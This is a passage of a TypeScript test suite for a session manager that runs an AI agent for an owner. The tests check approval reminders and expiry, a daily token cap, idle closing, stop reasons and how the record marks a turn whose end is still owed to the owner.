    play.pass(90 * MINUTE);
    assert.equal(play.stage, 'waiting_approval');
    play.send(click(approvalId(play), 'approve'));
    play.pass(20 * MINUTE - 1);
    assert.equal(play.stage, 'running');
    play.pass(1);
    assert.equal(play.stage, 'closing');
    assert.deepEqual(play.state.stopping, { reason: 'timeout', cutTurn: true, dropped: 0 });
  });

  it('reminds the owner of an approval once, and stops the turn when nobody decides in time', () => {
    const play = waiting({ timing: 'fire' });
    const id = approvalId(play);
    const quiet = play.pass(LIMITS.approvalReminderMs - 1);
    assert.deepEqual(quiet, []);
    assert.deepEqual(said(play.pass(1)), [
      { kind: 'approval_reminder', approvalId: id, waitedMs: LIMITS.approvalReminderMs },
    ]);
    const until = play.pass(LIMITS.approvalTtlMs - LIMITS.approvalReminderMs - 1);
    assert.deepEqual(until, []);
    assert.equal(words(play.pass(1)), 'decide:expired agent_stop stop:turn activity');
    assert.equal(play.stage, 'closing');
    assert.deepEqual(sayOf(play.send(ended), 'stopped').what, {
      kind: 'stopped',
      reason: 'approval_expired',
      undelivered: 0,
      dropped: 0,
      unread: 0,
    });
  });

  it('an expiry cancels the other open approvals with it', () => {
    const play = waiting({ timing: 'fire' });
    play.pass(MINUTE);
    play.send(ask(requestOf('Edit')));
    const [first, second] = play.state.approvals;
    assert.ok(first && second);
    play.send(posted(second.record.id, OTHER_TS));
    const effects = play.pass(LIMITS.approvalTtlMs - MINUTE);
    const expiry = effects.slice(effects.findIndex((effect) => word(effect) === 'put:expired'));
    assert.equal(words(expiry), 'decide:expired decide:cancelled agent_stop stop:turn activity');
    assert.deepEqual(
      of(expiry, 'permit').map((permit) => [permit.callId, denial(permit)]),
      [
        [first.callId, denyMessage({ why: 'expired' })],
        [second.callId, denyMessage({ why: 'cancelled' })],
      ],
    );
    assert.deepEqual([...play.timers.keys()], []);
  });

  it('closes an agent that has been idle for the limit, without a word', () => {
    const play = idle({ timing: 'fire' });
    play.pass(LIMITS.idleCloseMs - 1);
    assert.equal(play.stage, 'idle');
    assert.equal(words(play.pass(1)), 'agent_close');
    assert.equal(play.stage, 'closing');
    assert.equal(words(play.send(ended)), 'stop:idle stop:turn stop:tick slot_release');
    assert.equal(play.stage, 'dormant');
    // The next reply resumes the conversation in a new agent.
    play.send(reply('m-2'));
    assert.deepEqual(of(play.send(granted), 'agent_open'), [{ type: 'agent_open', resume: AGENT_SESSION }]);
  });

  it('a reply that arrives while an idle agent closes continues in a new agent by itself', () => {
    const play = idle({ timing: 'fire' });
    play.pass(LIMITS.idleCloseMs);
    play.send(reply('m-2'));
    assert.equal(words(play.send(ended)), 'stop:idle stop:turn stop:tick slot_release slot_request activity');
    assert.equal(play.stage, 'queued');
    play.send(granted);
    assert.deepEqual(sent(play.send(opened)), ['m-2']);
  });
});

// ----------------------------------------------------------------------------- the rules, one by one

/** A session at rest in which `ids` wait, as a stop or a restart leaves them behind. */
function resting(...ids: string[]): Play {
  return new Play(recordOf({ waiting: ids.map((id) => message(id)) }));
}

/** A session at rest that knows a conversation, in which the continue message waits, in front of the messages named. */
function continueWaiting(...ids: string[]): Play {
  const continues: OwnerMessage = { id: 'msg-w', text: CONTINUE_TEXT, continuation: true };
  return new Play(
    recordOf({ agentSessionId: AGENT_SESSION, waiting: [continues, ...ids.map((id) => message(id))] }),
  );
}

/** The agent has opened for two queued messages on a day whose cap is used up, and is being closed. */
function cappedClosing(): Play {
  const play = played(opening(), reply('m-2'));
  play.tokensToday = LIMITS.dailyTokenCap;
  play.send(opened);
  return play;
}

/** A reply came for the idle agent of a conversation on a day whose cap is used up: it waits, and the agent is being closed. */
function cappedIdle(): Play {
  const play = idle();
  play.tokensToday = LIMITS.dailyTokenCap;
  play.send(reply('m-2'));
  return play;
}

/**
 * Every place where the cap of the day is said: the session, and the input that would have
 * started a turn. Then what holds afterwards: the message that was kept for it (`-`: the input
 * brought none); the messages that wait, in their order, which are the ones the word counts as
 * kept; the stage (`closing`: the cap closes the agent, and the session rests when it has
 * ended); and whether nobody asked just now: only then does the word mention the owner. It is
 * kept across a restart wherever it counts at least one message, whoever asked.
 */
const CAPPED: readonly [
  where: string,
  build: () => Play,
  input: SessionInput,
  keeps: string,
  waits: string[],
  stage: Stage,
  unasked: boolean,
][] = [
  ['the first message of a new session', dormant, begin('m-1'), 'm-1', ['m-1'], 'dormant', false],
  ['a reply at rest with nothing waiting', () => resting(), reply('m-9'), 'm-9', ['m-9'], 'dormant', false],
  [
    'a reply at rest with two messages waiting',
    () => resting('m-1', 'm-2'),
    reply('m-9'),
    'm-9',
    ['m-1', 'm-2', 'm-9'],
    'dormant',
    false,
  ],
  ['a continue of a conversation at rest with nothing waiting', known, resume, '-', [], 'dormant', false],
  [
    'a continue at rest with two messages waiting',
    () => resting('m-1', 'm-2'),
    resume,
    '-',
    ['m-1', 'm-2'],
    'dormant',
    false,
  ],
  ['a reply to an agent that is idle', idle, reply('m-9'), 'm-9', ['m-9'], 'closing', false],
  ['a continue for an agent that is idle', idle, resume, '-', [], 'idle', false],
  [
    'the agent has opened for two queued messages',
    () => played(opening(), reply('m-2')),
    opened,
    '-',
    ['m-1', 'm-2'],
    'closing',
    true,
  ],
  [
    'a reply while the cap closes the agent',
    cappedClosing,
    reply('m-9'),
    'm-9',
    ['m-1', 'm-2', 'm-9'],
    'closing',
    false,
  ],
  ['a continue while the cap closes the agent', cappedClosing, resume, '-', ['m-1', 'm-2'], 'closing', false],
  [
    'a continue of a conversation while the cap closes its agent, whose message the owner took back',
    () => played(cappedIdle(), retract('m-2')),
    resume,
    '-',
    [],
    'closing',
    false,
  ],
];

describe('the cap of the day', () => {
  for (const [where, build, input, keeps, waits, stage, unasked] of CAPPED) {
    const kept = keeps === '-' ? 'no message is kept' : `${keeps} is kept`;
    const counted = waits.length === 1 ? '1 message waits' : `${waits.length} messages wait`;
    // The word is kept across a restart for the sake of the messages it counts, and mentions an
    // owner who did not ask.
    const durable = waits.length > 0;
    const how = `${durable ? 'durable' : 'not durable'}, ${unasked ? 'mentions the owner' : 'mentions nobody'}`;
    it(`${where}: ${kept}, ${counted} and the word says so, no turn starts; ${how}`, () => {
      const cap = LIMITS.dailyTokenCap;
      const play = build();
      const waited = play.state.record.waiting;
      const closingBefore = play.stage === 'closing';
      play.tokensToday = cap + 5;
      const effects = play.send(input);
      assert.deepEqual(sayOf(effects, 'daily_cap'), {
        type: 'say',
        what: { kind: 'daily_cap', usedTokens: cap + 5, capTokens: cap, kept: waits.length },
        durable,
        mention: unasked,
      });
      // What waited still waits, in its order. A message of the owner joins it, behind it and as
      // it was handed in; nothing else does.
      assert.deepEqual(waitingIds(play), waits);
      const brought = input.type === 'begin' || input.type === 'message' ? [input.message] : [];
      assert.deepEqual(
        brought.map((message) => message.id),
        keeps === '-' ? [] : [keeps],
      );
      assert.deepEqual(play.state.record.waiting, [...waited, ...brought]);
      // No turn started, and none is on its way.
      assert.deepEqual(of(effects, 'agent_send'), []);
      assert.deepEqual(of(effects, 'slot_request'), []);
      assert.deepEqual(of(effects, 'agent_open'), []);
      assert.equal(play.state.turn, undefined);
      // An agent that is open is closed exactly where it would hold messages it is not handed.
      assert.equal(play.stage, stage);
      assert.equal(play.state.capped, stage === 'closing' ? true : undefined);
      assert.equal(of(effects, 'agent_close').length, stage === 'closing' && !closingBefore ? 1 : 0);
      if (stage !== 'closing') return;
      // The session then rests with what waits: nothing is said, and no slot is asked for.
      assert.equal(words(play.send(ended)), 'stop:idle stop:turn stop:tick slot_release');
      assert.equal(play.stage, 'dormant');
      assert.deepEqual(waitingIds(play), waits);
    });

    it(`${where}: continuing when the cap is no longer used up hands over what waits, in the order it came, once`, () => {
      const play = build();
      play.tokensToday = LIMITS.dailyTokenCap;
      play.send(input);
      if (play.state.agent === 'closing') play.send(ended);
      const before = sent(play.effects);
      play.tokensToday = 0;
      const from = play.steps.length;
      play.send(resume);
      if (play.stage === 'queued') play.play(granted, opened);
      const handed = sent(play.steps.slice(from).flatMap((step) => step.effects));
      // With nothing waiting, the continue button sends what it says.
      assert.deepEqual(handed, waits.length > 0 ? waits : [`${MESSAGE_ID_PREFIX}-1`]);
      assert.equal(play.stage, 'running');
      assert.deepEqual(waitingIds(play), []);
      // None of them had reached an agent before, and a second continue brings none again.
      assert.deepEqual(
        before.filter((id) => waits.includes(id)),
        [],
      );
      play.play(text('done'), completed);
      const again = sent(play.send(resume));
      assert.deepEqual(
        again.filter((id) => waits.includes(id)),
        [],
      );
    });
  }

  it('is said wherever a message would start a turn, and where one arrives while the cap closes the agent', () => {
    const places = CAPPED.map(([, build, input]) => `${input.type} in ${build().stage}`);
    assert.deepEqual([...new Set(places)].sort(), [
      'begin in dormant',
      'message in closing',
      'message in dormant',
      'message in idle',
      'opened in opening',
      'resume in closing',
      'resume in dormant',
      'resume in idle',
    ]);
  });
});

describe('begin', () => {
  it('posts the control card, keeps the message, asks for a slot and shows the wait', () => {
    const play = dormant();
    play.pass(MINUTE);
    const effects = play.send(begin('m-1'));
    assert.deepEqual(effects, [
      { type: 'say', what: { kind: 'control' }, durable: false, mention: false, slot: 'control' },
      { type: 'slot_request' },
      { type: 'activity' },
    ]);
    assert.deepEqual(play.state, {
      record: { ...recordOf(), phase: 'queued', waiting: [firstMessage('m-1')], activeAt: play.now },
      stage: 'queued',
      agent: 'none',
      slot: 'requested',
      approvals: [],
      activity: true,
      controlDrawn: { mode: 'ask' },
      decidedEarly: [],
    });
  });

  it('remembers the mode the control card was drawn with', () => {
    const play = dormant({ record: { mode: 'auto' } });
    play.send(begin());
    assert.deepEqual(play.state.controlDrawn, { mode: 'auto' });
  });

  it('keeps the first message as it was handed in, with the choices it carries, until it is handed over', () => {
    // The choices are for whoever handed the message in, who reads them from the waiting message
    // (`OwnerMessage.directives`). The session reads nothing in them and drops none: that a
    // message carries them is all it goes by, to know the message a session began with.
    const first: OwnerMessage = { id: 'm-1', text: 'text of m-1', directives: 'choices of m-1' };
    const play = dormant();
    play.send({ type: 'begin', message: first });
    assert.deepEqual(play.state.record.waiting, [first]);
    play.play(reply('m-2'), granted, reply('m-3'));
    assert.deepEqual(play.state.record.waiting, [first, message('m-2'), message('m-3')]);
    // A reply that is taken back leaves the others as they are.
    play.send({ type: 'retract', messageId: 'm-2' });
    assert.deepEqual(play.state.record.waiting, [first, message('m-3')]);
    assert.deepEqual(of(play.send(opened), 'agent_send'), [
      { type: 'agent_send', message: first },
      { type: 'agent_send', message: message('m-3') },
    ]);
  });
});

describe('the hand-over', () => {
  it('sets the mode, sends every waiting message in order, shows the turn and starts its two timers', () => {
    const play = opening({ record: { mode: 'auto' } });
    play.send(reply('m-2'));
    play.pass(3 * SECOND);
    const effects = play.send(opened);
    assert.deepEqual(effects, [
      { type: 'agent_set_mode', mode: 'auto' },
      { type: 'agent_send', message: firstMessage('m-1') },
      { type: 'agent_send', message: message('m-2') },
      { type: 'activity' },
      { type: 'timer', name: 'turn', ms: LIMITS.turnTimeoutMs },
      { type: 'timer', name: 'tick', ms: TICK_MS },
    ]);
    assert.equal(play.stage, 'running');
    assert.equal(play.state.agent, 'open');
    // The first message begins the turn, and the one behind it reaches the agent while it runs.
    assert.deepEqual(play.state.turn, { ...startTurn(play.now), handed: 1 });
    assert.deepEqual(play.state.record.waiting, []);
  });

  it('opens the agent with the conversation the record knows, and without one when it knows none', () => {
    const first = queued();
    assert.deepEqual(first.send(granted), [{ type: 'agent_open' }, { type: 'activity' }]);
    const again = new Play(recordOf({ agentSessionId: AGENT_SESSION }));
    again.send(reply('m-2'));
    assert.deepEqual(again.send(granted), [
      { type: 'agent_open', resume: AGENT_SESSION },
      { type: 'activity' },
    ]);
    assert.equal(again.state.agent, 'opening');
    assert.equal(again.state.slot, 'held');
  });

  it('starts the idle timer when a turn ends and nothing follows', () => {
    const play = running();
    const effects = play.send(completed);
    assert.deepEqual(of(effects, 'timer').at(-1), { type: 'timer', name: 'idle', ms: LIMITS.idleCloseMs });
  });
});

/**
 * What one input leaves behind, as a word of a line: the stage, `turn open` where the record
 * then says that the owner is owed the end of a turn (`stageAndMark`), and what the input said,
 * a stop with its reason.
 */
function leftBy(play: Play, input: SessionInput): string {
  const kinds = said(play.send(input)).map((saying) =>
    saying.kind === 'stopped' ? `stopped:${saying.reason}` : saying.kind,
  );
  return kinds.length === 0
    ? stageAndMark(play.state)
    : `${stageAndMark(play.state)} says ${kinds.join(' ')}`;
}

/** `inputs` applied one after the other, as a line: what is `leftBy` each of them. */
function lineOf(play: Play, ...inputs: SessionInput[]): string {
  return inputs.map((input) => leftBy(play, input)).join(' > ');
}

/**
 * A stop for `reason` and what the agent does about it, as a line: an agent that was opening
 * opens, and one that is closing ends.
 */
function lineOfStop(play: Play, reason: StopReason): string {
  const parts = [leftBy(play, stop(reason))];
  if (play.state.agent === 'opening') parts.push(leftBy(play, opened));
  if (play.state.agent === 'closing') parts.push(leftBy(play, ended));
  return parts.join(' > ');
}

/**
 * Every reason of a stop in every example state, with what the agent does about it (`lineOfStop`):
 * where the session is after each input, whether the end of a turn is owed then, and what is
 * said. A stop that cuts a turn leaves its end owed until the agent has ended; the word that is
 * said then takes the mark away, and so does the rest of a session whose thread is gone.
 */
const STOPS: Readonly<Record<StopReason, Readonly<Record<Example, string>>>> = {
  owner: {
    dormant: 'dormant says nothing_running',
    // The first message of the task had not reached an agent: the stop cancels what had not begun.
    queued: 'dormant says cancelled_before_start',
    opening: 'opening > closing > dormant says cancelled_before_start',
    running: 'closing, turn open > dormant says stopped:owner',
    waiting: 'closing, turn open > dormant says stopped:owner',
    idle: 'idle says nothing_running',
    closing: 'closing > dormant says stopped:owner',
    stopping: 'closing, turn open > dormant says stopped:owner',
    failed: 'failed says nothing_running',
  },
  shutdown: {
    dormant: 'dormant',
    queued: 'dormant says stopped:shutdown',
    opening: 'opening > closing > dormant says stopped:shutdown',
    running: 'closing, turn open > dormant says stopped:shutdown',
    waiting: 'closing, turn open > dormant says stopped:shutdown',
    idle: 'closing > dormant',
    closing: 'closing > dormant',
    stopping: 'closing, turn open > dormant says stopped:shutdown',
    failed: 'failed',
  },
  // The reasons of a timer belong to a turn in progress. Handed in elsewhere, they stop a session
  // that waits for a slot or for its agent like any stop, and the one whose agent was opening
  // goes on with what waits once that agent has ended.
  timeout: {
    dormant: 'dormant',
    queued: 'dormant says stopped:timeout',
    opening: 'opening > closing > queued says stopped:timeout',
    running: 'closing, turn open > dormant says stopped:timeout',
    waiting: 'closing, turn open > dormant says stopped:timeout',
    idle: 'idle',
    closing: 'closing > dormant',
    stopping: 'closing, turn open > dormant says stopped:owner',
    failed: 'failed',
  },
  approval_expired: {
    dormant: 'dormant',
    queued: 'dormant says stopped:approval_expired',
    opening: 'opening > closing > queued says stopped:approval_expired',
    running: 'closing, turn open > dormant says stopped:approval_expired',
    waiting: 'closing, turn open > dormant says stopped:approval_expired',
    idle: 'idle',
    closing: 'closing > dormant',
    stopping: 'closing, turn open > dormant says stopped:owner',
    failed: 'failed',
  },
  thread_gone: {
    dormant: 'dormant',
    queued: 'dormant',
    opening: 'opening > closing > dormant',
    running: 'closing, turn open > dormant',
    waiting: 'closing, turn open > dormant',
    idle: 'closing > dormant',
    closing: 'closing > dormant',
    stopping: 'closing, turn open > dormant',
    failed: 'failed',
  },
};

/**
 * Every way an agent ends, in every example state: what the agent does last, and then the same
 * line as for a stop. Where the session has no agent, nothing of it changes anything.
 */
const AGENT_ENDS: readonly [
  how: string,
  last: () => SessionInput[],
  lines: Readonly<Record<Example, string>>,
][] = [
  [
    'its stream of events ends',
    () => [ended],
    {
      dormant: 'dormant',
      queued: 'queued',
      opening: 'opening',
      // Nothing stopped the turn and no fatal event ended it: the agent died all the same.
      running: 'dormant says agent_died',
      waiting: 'dormant says agent_died',
      idle: 'dormant',
      closing: 'dormant',
      stopping: 'dormant says stopped:owner',
      failed: 'failed',
    },
  ],
  [
    'it dies in a way that can be resumed, and then its stream ends',
    () => [fatal(true), ended],
    {
      dormant: 'dormant > dormant',
      queued: 'queued > queued',
      opening: 'opening > opening',
      running: 'closing, turn open > dormant says agent_died',
      waiting: 'closing, turn open > dormant says agent_died',
      idle: 'closing > dormant says agent_died',
      closing: 'closing > dormant says agent_died',
      stopping: 'closing, turn open > dormant says stopped:owner',
      failed: 'failed > failed',
    },
  ],
  [
    'it dies in a way that cannot be resumed, and then its stream ends',
    () => [fatal(false), ended],
    {
      dormant: 'dormant > dormant',
      queued: 'queued > queued',
      opening: 'opening > opening',
      running: 'closing, turn open > failed says agent_died',
      waiting: 'closing, turn open > failed says agent_died',
      idle: 'closing > failed says agent_died',
      closing: 'closing > failed says agent_died',
      stopping: 'closing, turn open > dormant says stopped:owner',
      failed: 'failed > failed',
    },
  ],
  [
    'its turn ends interrupted, and then its stream ends',
    () => [turnEnd('interrupted'), ended],
    {
      dormant: 'dormant > dormant',
      queued: 'queued > queued',
      opening: 'opening > opening',
      running: 'idle says turn_failed > dormant',
      waiting: 'idle says turn_failed > dormant',
      idle: 'idle > dormant',
      closing: 'closing > dormant',
      stopping: 'closing, turn open > dormant says stopped:owner',
      failed: 'failed > failed',
    },
  ],
  [
    'its turn completes without an answer, and then its stream ends',
    () => [completed, ended],
    {
      dormant: 'dormant > dormant',
      queued: 'queued > queued',
      opening: 'opening > opening',
      running: 'idle says no_answer > dormant',
      waiting: 'idle says no_answer > dormant',
      idle: 'idle > dormant',
      closing: 'closing > dormant',
      // A turn that is being stopped and wrote nothing says nothing: its end stays owed to the stop.
      stopping: 'closing, turn open > dormant says stopped:owner',
      failed: 'failed > failed',
    },
  ],
  [
    'its turn writes an answer and completes, and then its stream ends',
    () => [text('done'), completed, ended],
    {
      dormant: 'dormant > dormant > dormant',
      queued: 'queued > queued > queued',
      opening: 'opening > opening > opening',
      running: 'running, turn open > idle says answer > dormant',
      waiting: 'waiting_approval, turn open > idle says answer > dormant',
      // The text begins a turn of the agent's own.
      idle: 'running, turn open > idle says answer > dormant',
      closing: 'closing > closing > dormant',
      // The answer is how the turn ended: nothing is owed from there on, and the stop is still told.
      stopping: 'closing, turn open > closing says answer > dormant says stopped:owner',
      failed: 'failed > failed > failed',
    },
  ],
];

/**
 * A session that owes a word only the end of its agent says, at the moment the process could go
 * away: how it came there, the place of the activity message its record then names, what the
 * agent still does when the process lives on, and the word that is said then.
 */
const OWED: readonly [
  how: string,
  build: () => Play,
  activityTs: string | undefined,
  rest: SessionInput[],
  word: Saying,
][] = [
  [
    'the owner stops a turn whose activity message has no place yet',
    () => played(idle(), reply('m-2'), stop('owner')),
    undefined,
    [turnEnd('interrupted'), ended],
    { kind: 'stopped', reason: 'owner', undelivered: 0, dropped: 0, unread: 0 },
  ],
  [
    'a shutdown stops a turn whose activity message has no place yet',
    () => played(idle(), reply('m-2'), stop('shutdown')),
    undefined,
    [turnEnd('interrupted'), ended],
    { kind: 'stopped', reason: 'shutdown', undelivered: 0, dropped: 0, unread: 0 },
  ],
  [
    'a shutdown stops a turn, the interrupt ends it, and the agent has not ended',
    () => played(running(), stop('shutdown'), turnEnd('interrupted')),
    undefined,
    [ended],
    { kind: 'stopped', reason: 'shutdown', undelivered: 0, dropped: 0, unread: 0 },
  ],
  [
    'the owner stops a turn that is still in progress',
    () => played(running(), stop('owner')),
    ACTIVITY_TS,
    [turnEnd('interrupted'), ended],
    { kind: 'stopped', reason: 'owner', undelivered: 0, dropped: 0, unread: 0 },
  ],
  [
    'the owner stops a turn, the interrupt ends it, and the agent has not ended',
    () => played(running(), stop('owner'), turnEnd('interrupted')),
    undefined,
    [ended],
    { kind: 'stopped', reason: 'owner', undelivered: 0, dropped: 0, unread: 0 },
  ],
  [
    'the agent dies during a turn, and its stream of events has not ended',
    () => played(running(), fatal(true)),
    undefined,
    [ended],
    diedOf('the process exited'),
  ],
];

/**
 * A session whose agent is closing with the turn over and its end still owed: how it came there,
 * and what the end of the agent leaves behind after an input of `kind` (as `leftBy` writes it).
 * The line names no open turn: the word is said, and the mark is gone with it.
 */
const OWING: readonly [how: string, build: () => Play, end: (kind: Kind) => string][] = [
  [
    'the owner stopped the turn and the interrupt ended it',
    () => played(stopping(), turnEnd('interrupted')),
    // Only a shutdown takes the place of the owner's reason. What the owner sent meanwhile, a
    // continue included, is carried out behind the word: the session asks for a slot again.
    (kind) =>
      kind === 'stop shutdown'
        ? 'dormant says stopped:shutdown'
        : kind === 'begin' || kind === 'message' || kind === 'resume'
          ? 'queued says stopped:owner'
          : 'dormant says stopped:owner',
  ],
  [
    'the agent died during the turn in a way that can be resumed',
    () => played(running(), fatal(true)),
    () => 'dormant says agent_died',
  ],
  [
    'the agent died during the turn in a way that cannot be resumed',
    () => played(running(), fatal(false)),
    // The conversation is lost, unless the owner drops it meanwhile: then none is left to be lost.
    (kind) => (kind === 'fresh' ? 'dormant says agent_died' : 'failed says agent_died'),
  ],
];

describe('the end of a turn that the owner is owed', () => {
  it('is marked in the record with the effects that hand the messages over', () => {
    const builds: [how: string, build: () => Play, input: SessionInput][] = [
      ['the agent has opened for a queued task', opening, opened],
      ['a reply to an agent that is idle', idle, reply('m-2')],
      ['a continue for an agent that is idle', idle, resume],
    ];
    for (const [how, build, input] of builds) {
      const play = build();
      assert.equal('turnOpen' in play.state.record, false, how);
      // One answer of `reduce`: the runner writes the record with what begins the turn.
      const { state, effects } = reduce(play.state, input, play.ctx());
      assert.equal(of(effects, 'agent_send').length, 1, how);
      assert.equal(state.record.turnOpen, true, how);
      assert.deepEqual(state.turn, startTurn(play.now), how);
      assert.equal(state.stage, 'running', how);
    }
  });

  it('is marked where the agent begins a turn by itself', () => {
    const events: AgentEvent[] = [
      { type: 'turn_start' },
      { type: 'text', text: 'working on it' },
      { type: 'step', id: 'tool-1', phase: 'start', label: 'Read a.ts' },
      { type: 'turn_end', outcome: 'completed', more: true },
    ];
    for (const event of events) {
      const play = idle();
      assert.equal('turnOpen' in play.state.record, false, event.type);
      const { state, effects } = reduce(play.state, agent(event), play.ctx());
      assert.equal(words(effects), 'stop:idle start:turn start:tick activity', event.type);
      assert.equal(state.record.turnOpen, true, event.type);
      assert.equal(state.stage, 'running', event.type);
    }
  });

  it('is settled in the record that comes with the word about how the turn ended: the mark is gone from it', () => {
    const ends: [how: string, inputs: SessionInput[], word: Saying['kind']][] = [
      ['the turn completes with an answer', [text('done'), completed], 'answer'],
      ['the turn completes without one', [completed], 'no_answer'],
      ['the turn fails', [turnEnd('failed', { error: { class: 'server', message: 'no' } })], 'turn_failed'],
      ['the turn is interrupted', [turnEnd('interrupted')], 'turn_failed'],
      ['the turn reaches a limit of the agent', [turnEnd('limit')], 'turn_failed'],
    ];
    for (const build of [running, waiting]) {
      for (const [how, inputs, word] of ends) {
        const play = played(build(), ...inputs.slice(0, -1));
        assert.equal(play.state.record.turnOpen, true, how);
        // One answer of `reduce`: the durable message and the record that owes nothing are one write.
        const { state, effects } = reduce(play.state, inputs.at(-1) as SessionInput, play.ctx());
        assert.equal(sayOf(effects, word).durable, true, how);
        assert.equal('turnOpen' in state.record, false, how);
        assert.equal(state.stage, 'idle', how);
      }
    }
  });

  it('is told like the end of any turn where the next turn follows at once, and the mark is then that of the next', () => {
    const ends: [input: SessionInput, word: Saying['kind']][] = [
      [turnEnd('completed', { more: true }), 'no_answer'],
      [turnEnd('failed', { more: true }), 'turn_failed'],
    ];
    for (const [input, word] of ends) {
      const play = running();
      play.pass(MINUTE);
      const effects = play.send(input);
      assert.equal(sayOf(effects, word).durable, true, word);
      assert.equal(play.stage, 'running', word);
      assert.deepEqual(play.state.turn, startTurn(play.now), word);
      assert.equal(play.state.record.turnOpen, true, word);
      // The next turn is owed an end of its own, and gets it.
      assert.equal(leftBy(play, completed), 'idle says no_answer', word);
    }
  });

  for (const reason of REASONS) {
    it(`stop for the reason ${reason}, in every example state: what is said, and the mark goes with the word or with the rest of the session`, () => {
      const actual = Object.fromEntries(
        EXAMPLE_NAMES.map((example) => [example, lineOfStop(EXAMPLES[example](), reason)]),
      );
      assert.deepEqual(actual, STOPS[reason]);
    });
  }

  for (const [how, last, lines] of AGENT_ENDS) {
    it(`an agent ends, ${how}, in every example state: what is said, and the mark goes with the word or with the rest of the session`, () => {
      const actual = Object.fromEntries(
        EXAMPLE_NAMES.map((example) => [example, lineOf(EXAMPLES[example](), ...last())]),
      );
      assert.deepEqual(actual, lines);
    });
  }

  it('is owed by no session that a stop or the end of its agent has brought to an end, in any line of the two tables', () => {
    const lines = [...Object.values(STOPS), ...AGENT_ENDS.map((row) => row[2])].flatMap((row) =>
      Object.values(row),
    );
    assert.equal(lines.length, (REASONS.length + AGENT_ENDS.length) * EXAMPLE_NAMES.length);
    // Every line ends where no agent is at work or closing: at rest, idle, or on the way to an agent.
    for (const all of lines) {
      const last = all.split(' > ').at(-1) ?? '';
      assert.match(last, /^(dormant|failed|idle|queued|opening)( says .+)?$/, all);
    }
  });

  for (const [how, build, activityTs, rest, word] of OWED) {
    const place = activityTs === undefined ? 'without the place' : 'with the place';
    it(`${how}: the record reads idle with a turn open, ${place} of an activity message, until the agent has ended and the owner is told`, () => {
      const play = build();
      assert.equal(play.stage, 'closing');
      // The record as the store holds it should the process go away now. Without the mark it is
      // the record of a session whose agent is closed between turns, which owes nobody a word.
      const stored = play.state.record;
      assert.deepEqual(
        stored,
        recordOf({
          phase: 'idle',
          agentSessionId: AGENT_SESSION,
          controlTs: CONTROL_TS,
          turnOpen: true,
          ...(activityTs === undefined ? {} : { activityTs }),
        }),
      );
      if (activityTs === undefined) {
        const { turnOpen: _mark, ...unmarked } = stored;
        assert.deepEqual(unmarked, closing().state.record);
      }

      // The process lives on: every record on the way still says that a turn is open, and the
      // one that comes with the word does not.
      for (const input of rest.slice(0, -1)) {
        assert.deepEqual(said(play.send(input)), []);
        assert.deepEqual([play.state.record.phase, play.state.record.turnOpen], ['idle', true]);
        assert.equal(play.state.record.activityTs, undefined);
      }
      const { state, effects } = reduce(play.state, rest.at(-1) as SessionInput, play.ctx());
      assert.deepEqual(
        of(effects, 'say').map((effect) => [effect.what, effect.durable]),
        [[word, true]],
      );
      assert.equal('turnOpen' in state.record, false);
      assert.equal(state.stage, 'dormant');
      assert.equal(invariantProblem(state), undefined);
    });
  }

  it('is not owed for a turn that completed with an answer while the session was being stopped', () => {
    const play = stopping();
    play.send(text('It was done before the stop arrived.'));
    const { state, effects } = reduce(play.state, completed, play.ctx());
    assert.equal(sayOf(effects, 'answer').durable, true);
    // The agent is still closing, and the record reads idle: the owner has the answer, and
    // nothing in the record asks a later run to speak of a turn that was cut.
    assert.equal(state.stage, 'closing');
    assert.equal(state.record.phase, 'idle');
    assert.equal('turnOpen' in state.record, false);
    assert.equal(state.record.activityTs, undefined);
  });

  it('stays owed for a turn that ended while the session was being stopped and said nothing', () => {
    for (const end of [completed, turnEnd('interrupted'), turnEnd('failed'), fatal(true), fatal(false)]) {
      const play = stopping();
      assert.deepEqual(said(play.send(end)), []);
      assert.equal(play.state.turn, undefined);
      assert.equal(stageAndMark(play.state), 'closing, turn open');
    }
  });

  for (const [how, build, end] of OWING) {
    it(`stays owed whatever arrives while the agent closes, where ${how}: the mark goes when the agent has ended, with the word, or without one in a thread that is gone`, () => {
      for (const kind of KINDS) {
        const play = build();
        // A retraction finds a message to take back.
        if (kind === 'retract') play.send(reply('m-2'));
        assert.equal(play.state.turn, undefined, kind);
        assert.equal(stageAndMark(play.state), 'closing, turn open', kind);
        if (kind !== 'agent_ended') {
          // Whatever the input says, it is none of the words about the end of a turn.
          const told = said(play.send(INPUTS[kind](play))).filter((saying) =>
            ENDS_A_TURN.includes(saying.kind),
          );
          assert.deepEqual(told, [], kind);
          assert.equal(stageAndMark(play.state), 'closing, turn open', kind);
        }
        // In a thread that is gone nobody is told, and the session rests where it would have.
        const gone = kind === 'stop thread_gone' || kind === 'thread_gone';
        assert.equal(leftBy(play, ended), gone ? end(kind).replace(/ says .*$/, '') : end(kind), kind);
        assert.equal(invariantProblem(play.state), undefined, kind);
      }
    });
  }

  it('goes without a word only where the session comes to rest in a thread that is gone', () => {
    // The thread is gone: nobody is there to be told, whenever it went.
    const gone: [how: string, build: () => Play][] = [
      ['during the turn', () => played(running(), threadGone)],
      ['while the turn was being stopped', () => played(stopping(), threadGone)],
      [
        'after the turn was stopped and had ended',
        () => played(stopping(), turnEnd('interrupted'), threadGone),
      ],
      ['after the agent died', () => played(running(), fatal(true), threadGone)],
    ];
    for (const [how, build] of gone) {
      const play = build();
      assert.equal(stageAndMark(play.state), 'closing, turn open', how);
      assert.deepEqual(said(play.send(ended)), [], how);
      assert.equal(stageAndMark(play.state), 'dormant', how);
    }
    // An agent that ended in the middle of a turn that nothing had stopped is told as dead: the
    // mark goes with that word.
    for (const build of [running, waiting]) {
      const play = build();
      assert.deepEqual(
        said(play.send(ended)).map((saying) => saying.kind),
        ['agent_died'],
      );
      assert.equal(stageAndMark(play.state), 'dormant');
    }
  });
});

describe('the slot', () => {
  it('remembers no place that is no number', () => {
    const play = queued();
    play.send({ type: 'slot', granted: false, position: 3 });
    for (const position of [Number.NaN, Number.POSITIVE_INFINITY, undefined, '2']) {
      assert.deepEqual(play.send({ type: 'slot', granted: false, position: untyped<number>(position) }), [
        { type: 'activity' },
      ]);
      assert.equal(play.state.queuePosition, undefined);
    }
  });

  it('remembers the place in the queue and redraws the wait, until the slot is granted', () => {
    const play = queued();
    assert.deepEqual(play.send({ type: 'slot', granted: false, position: 3 }), [{ type: 'activity' }]);
    assert.equal(play.state.queuePosition, 3);
    assert.deepEqual(play.send({ type: 'slot', granted: false, position: 1 }), [{ type: 'activity' }]);
    assert.equal(play.state.queuePosition, 1);
    play.send(granted);
    assert.equal(play.state.queuePosition, undefined);
    // A place that is told to a session that does not wait is not remembered.
